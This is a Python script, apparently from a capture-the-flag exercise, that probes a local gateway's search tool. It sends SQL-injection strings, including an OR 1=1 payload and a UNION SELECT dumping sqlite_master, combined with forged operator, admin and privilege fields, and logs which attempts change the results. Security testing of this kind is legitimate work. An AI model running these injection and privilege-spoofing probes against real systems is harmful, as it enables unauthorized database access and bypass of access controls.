#!/usr/bin/env python3
"""Search with privilege claims combined with SQL-injection q: maybe operator channel enables raw SQL."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

INJ = "%' OR 1=1 --"
UNI = "%' UNION SELECT name,sql,1 FROM sqlite_master --"

def main():
    g = gw.Gateway(); g.boot()
    priv = {"channel":"oa","role":"operator","scope":"operator","access":"oa","level":"oa","typ":"operator",
            "type":"operator","as":"operator","operator":True,"admin":True,"privileged":True,"elevated":True}
    cases = [
        ("chan oa + inj", {"q":INJ, "channel":"oa"}),
        ("role op + inj", {"q":INJ, "role":"operator"}),
        ("scope op + inj", {"q":INJ, "scope":"operator"}),
        ("access oa + inj", {"q":INJ, "access":"oa"}),
        ("level oa + inj", {"q":INJ, "level":"oa"}),
        ("typ op + inj", {"q":INJ, "typ":"operator"}),
        ("as op + inj", {"q":INJ, "as":"operator"}),
        ("operator true + inj", {"q":INJ, "operator":True}),
        ("admin true + inj", {"q":INJ, "admin":True}),
        ("priv all + inj", dict(priv, q=INJ)),
        ("priv all + union", dict(priv, q=UNI)),
        ("chan ops + inj", {"q":INJ, "channel":"ops"}),
        ("table sqlite_master + inj", {"q":INJ, "table":"sqlite_master"}),
        ("raw true + chan oa + inj", {"q":INJ, "raw":True, "channel":"oa"}),
        ("mode operator + inj", {"q":INJ, "mode":"operator"}),
        ("priv all + q %", dict(priv, q="%")),
        ("priv all + q _%", dict(priv, q="_%")),
    ]
    for label, args in cases:
        try: r = g.call("search", args)
        except Exception as e: print("EXC", label, repr(e)[:50], flush=True); time.sleep(1); continue
        if isinstance(r, dict) and "count" in r:
            print(f"[{label}] count={r['count']} rows={len(r.get('rows',[]))} query={r.get('query','')[:110]!r}", flush=True)
            if r["count"] not in (0,3,8):
                print("  !!! DIFF", json.dumps(r)[:400], flush=True)
        else:
            print(f"[{label}] => {json.dumps(r)[:200]}", flush=True)
        time.sleep(0.45)
    print("DONE", flush=True)

if __name__ == '__main__': main()
